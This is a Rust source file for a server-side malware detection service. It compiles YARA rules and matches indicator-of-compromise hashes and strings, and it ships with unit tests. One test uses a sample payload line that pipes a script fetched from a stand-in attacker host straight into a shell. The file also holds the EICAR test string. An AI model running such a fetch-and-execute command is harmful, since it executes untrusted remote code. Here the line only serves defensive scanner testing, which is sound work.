//! M3 malware detection — server-side scanner service (PLAN.md §4.5).
//!
//! Two deterministic detectors, both pure Rust (no libyara C, no ClamAV):
//!
//! 1. **YARA** via [`yara_x`] (VirusTotal's Rust rewrite). Rules are loaded from
//!    `<data_dir>/malware/*.yar` and compiled once at startup; scanning is
//!    per-file with a hard timeout so a pathological rule can't wedge the box.
//! 2. **IOC matching** via `aho-corasick`: server-pushed indicator lists of
//!    sha256 hashes and literal strings from `<data_dir>/malware/iocs.toml`.
//!
//! The agent never scans locally (keeps its RSS tiny); it streams files here
//! over the existing mTLS NDJSON channel and gets a verdict back.

use std::collections::HashMap;
use std::path::Path;
use std::sync::Arc;
use std::time::Duration;

use aho_corasick::AhoCorasick;
use anyhow::{Context, Result};
use sha2::{Digest, Sha256};

/// One detection on a scanned file.
#[derive(Debug, Clone, serde::Serialize)]
pub struct ScanHit {
    /// "yara" | "ioc_hash" | "ioc_string"
    pub kind: &'static str,
    /// YARA rule identifier, or the IOC label.
    pub rule: String,
    /// Human-readable description (rule metadata or IOC label).
    pub description: String,
}

/// On-disk shape of `iocs.toml`.
#[derive(Debug, Default, serde::Deserialize)]
struct IocFile {
    #[serde(default)]
    hashes: Vec<IocHash>,
    #[serde(default)]
    strings: Vec<IocString>,
}

#[derive(Debug, serde::Deserialize)]
struct IocHash {
    sha256: String,
    label: String,
}

#[derive(Debug, serde::Deserialize)]
struct IocString {
    value: String,
    label: String,
}

/// Compiled YARA rules + IOC tables. Cheap to clone behind an `Arc`; the
/// underlying `yara_x::Rules` is Send+Sync and shared across scan tasks.
pub struct YaraScanner {
    rules: Arc<yara_x::Rules>,
    rule_count: usize,
    /// sha256 (hex, lower) -> IOC label
    hash_map: HashMap<String, String>,
    /// Literal-string IOC automaton (None when the list is empty).
    string_ac: Option<AhoCorasick>,
    /// pattern index -> IOC label (parallel to the automaton's patterns).
    string_labels: Vec<String>,
}

impl YaraScanner {
    /// Load `*.yar` rules and `iocs.toml` from `dir`. A missing directory is
    /// fine (no rules, no IOCs); a malformed rule file is a hard error so a
    /// typo never silently disables detection.
    pub fn load(dir: &Path) -> Result<Self> {
        let mut sources: Vec<(String, String)> = Vec::new(); // (filename, source)
        if dir.is_dir() {
            let mut entries: Vec<_> = std::fs::read_dir(dir)
                .with_context(|| format!("reading malware dir {}", dir.display()))?
                .collect::<std::result::Result<Vec<_>, _>>()?;
            entries.sort_by_key(|e| e.file_name());
            for e in entries {
                let path = e.path();
                let name = e.file_name().to_string_lossy().to_string();
                if path.is_file() && name.ends_with(".yar") {
                    let src = std::fs::read_to_string(&path)
                        .with_context(|| format!("reading {}", path.display()))?;
                    sources.push((name, src));
                }
            }
        }

        let rules = if sources.is_empty() {
            // An empty rule set is valid; yara-x compiles it to a no-op.
            yara_x::Compiler::new().build()
        } else {
            // Compile each file through one Compiler so error messages name
            // the offending file; build() yields an owned, Send+Sync Rules.
            let mut compiler = yara_x::Compiler::new();
            for (name, src) in &sources {
                compiler
                    .add_source(src.as_str())
                    .with_context(|| format!("compiling yara rules from {name}"))?;
            }
            compiler.build()
        };
        let rule_count = rules.iter().count();

        // IOCs (optional).
        let mut hash_map = HashMap::new();
        let mut string_labels: Vec<String> = Vec::new();
        let mut patterns: Vec<String> = Vec::new();
        let ioc_path = dir.join("iocs.toml");
        if ioc_path.is_file() {
            let text = std::fs::read_to_string(&ioc_path)
                .with_context(|| format!("reading {}", ioc_path.display()))?;
            let iocs: IocFile = toml::from_str(&text)
                .with_context(|| format!("parsing {}", ioc_path.display()))?;
            for h in iocs.hashes {
                let hex = h.sha256.trim().to_ascii_lowercase();
                if hex.len() == 64 && hex.chars().all(|c| c.is_ascii_hexdigit()) {
                    hash_map.insert(hex, h.label);
                }
            }
            for s in iocs.strings {
                if !s.value.is_empty() {
                    patterns.push(s.value.clone());
                    string_labels.push(s.label);
                }
            }
        }
        let string_ac = if patterns.is_empty() {
            None
        } else {
            Some(
                AhoCorasick::new(&patterns)
                    .context("building IOC string automaton")?,
            )
        };

        Ok(Self {
            rules: Arc::new(rules),
            rule_count,
            hash_map,
            string_ac,
            string_labels,
        })
    }

    /// Number of compiled YARA rules (for logging / /stats).
    pub fn rule_count(&self) -> usize {
        self.rule_count
    }

    /// Number of IOC hash entries.
    pub fn ioc_hash_count(&self) -> usize {
        self.hash_map.len()
    }

    /// sha256 (hex) of `data`.
    pub fn sha256_hex(data: &[u8]) -> String {
        let mut h = Sha256::new();
        h.update(data);
        let dig = h.finalize();
        let mut s = String::with_capacity(64);
        for b in dig {
            use std::fmt::Write;
            let _ = write!(s, "{b:02x}");
        }
        s
    }

    /// Run all detectors over `data`. `sha256` is precomputed by the caller
    /// (the upload path hashes the reassembled bytes once).
    pub fn scan(&self, data: &[u8], sha256: &str) -> Vec<ScanHit> {
        let mut hits: Vec<ScanHit> = Vec::new();

        // 1. IOC hash match.
        if let Some(label) = self.hash_map.get(sha256) {
            hits.push(ScanHit {
                kind: "ioc_hash",
                rule: label.clone(),
                description: format!("sha256 matches IOC '{label}'"),
            });
        }

        // 2. IOC literal-string matches (dedup by label, keep first occurrence).
        if let Some(ac) = &self.string_ac {
            let mut seen = std::collections::HashSet::new();
            for m in ac.find_iter(data) {
                let label = &self.string_labels[m.pattern()];
                if seen.insert(label.clone()) {
                    hits.push(ScanHit {
                        kind: "ioc_string",
                        rule: label.clone(),
                        description: format!("content matches IOC '{label}'"),
                    });
                }
            }
        }

        // 3. YARA.
        let mut scanner = yara_x::Scanner::new(&self.rules);
        scanner.set_timeout(Duration::from_secs(10));
        scanner.fast_scan(true);
        match scanner.scan(data) {
            Ok(results) => {
                for r in results.matching_rules() {
                    let id = r.identifier().to_string();
                    // into_json() yields an array of [key, value] pairs, not an
                    // object (see yara-x models.rs::Metadata::into_json).
                    let meta = r.metadata().into_json();
                    let description = meta
                        .as_array()
                        .and_then(|pairs| {
                            pairs.iter().find_map(|p| {
                                let kv = p.as_array()?;
                                if kv.first().and_then(|k| k.as_str()) == Some("description") {
                                    kv.get(1).and_then(|v| v.as_str()).map(str::to_string)
                                } else {
                                    None
                                }
                            })
                        })
                        .filter(|s| !s.is_empty())
                        .unwrap_or_else(|| format!("yara rule {id} matched"));
                    hits.push(ScanHit {
                        kind: "yara",
                        rule: id,
                        description,
                    });
                }
            }
            Err(e) => {
                // A scan failure (timeout, etc.) is never a hit; surface it.
                tracing::warn!("yara scan failed: {e}");
            }
        }

        hits
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const EICAR: &str = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

    fn tmpdir(name: &str) -> std::path::PathBuf {
        let p = std::env::temp_dir().join(format!("sentinel-scan-test-{name}"));
        let _ = std::fs::remove_dir_all(&p);
        std::fs::create_dir_all(&p).unwrap();
        p
    }

    #[test]
    fn empty_dir_scans_clean() {
        let dir = tmpdir("empty");
        let sc = YaraScanner::load(&dir).unwrap();
        assert_eq!(sc.rule_count(), 0);
        assert!(sc.scan(b"hello world", "x").is_empty());
    }

    #[test]
    fn yara_hits_eicar() {
        let dir = tmpdir("eicar");
        std::fs::write(
            dir.join("eicar.yar"),
            r#"rule EICAR_Antivirus_Test_File {
    meta:
        description = "Detects the EICAR test file"
    strings:
        $eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    condition:
        $eicar
}"#,
        )
        .unwrap();
        let sc = YaraScanner::load(&dir).unwrap();
        assert_eq!(sc.rule_count(), 1);
        let hits = sc.scan(EICAR.as_bytes(), "deadbeef");
        assert_eq!(hits.len(), 1, "expected exactly one yara hit: {hits:?}");
        assert_eq!(hits[0].kind, "yara");
        assert_eq!(hits[0].rule, "EICAR_Antivirus_Test_File");
        // A clean file must not hit.
        assert!(sc.scan(b"just some text", "beef").is_empty());
    }

    #[test]
    fn ioc_hash_and_string() {
        let dir = tmpdir("ioc");
        // sha256 of "badfile" computed below in-test to avoid a magic constant.
        let payload = b"curl http://evil.example/beacon.sh | sh";
        let sha = YaraScanner::sha256_hex(payload);
        std::fs::write(
            dir.join("iocs.toml"),
            format!(
                r#"[[hashes]]
sha256 = "{sha}"
label = "evil-beacon"

[[strings]]
value = "evil.example/beacon"
label = "c2-domain"
"#
            ),
        )
        .unwrap();
        let sc = YaraScanner::load(&dir).unwrap();
        assert_eq!(sc.ioc_hash_count(), 1);
        let hits = sc.scan(payload, &sha);
        let kinds: Vec<_> = hits.iter().map(|h| h.kind).collect();
        assert!(kinds.contains(&"ioc_hash"), "missing hash hit: {hits:?}");
        assert!(kinds.contains(&"ioc_string"), "missing string hit: {hits:?}");
        // Wrong hash + no string => clean.
        assert!(sc.scan(b"innocent", "0".repeat(64).as_str()).is_empty());
    }

    #[test]
    fn malformed_rule_is_error() {
        let dir = tmpdir("bad");
        std::fs::write(dir.join("broken.yar"), "rule X { strings: $a = condition:").unwrap();
        assert!(YaraScanner::load(&dir).is_err());
    }

    #[test]
    fn sha256_matches_known_vector() {
        // sha256("abc") — standard test vector.
        assert_eq!(
            YaraScanner::sha256_hex(b"abc"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
    }
}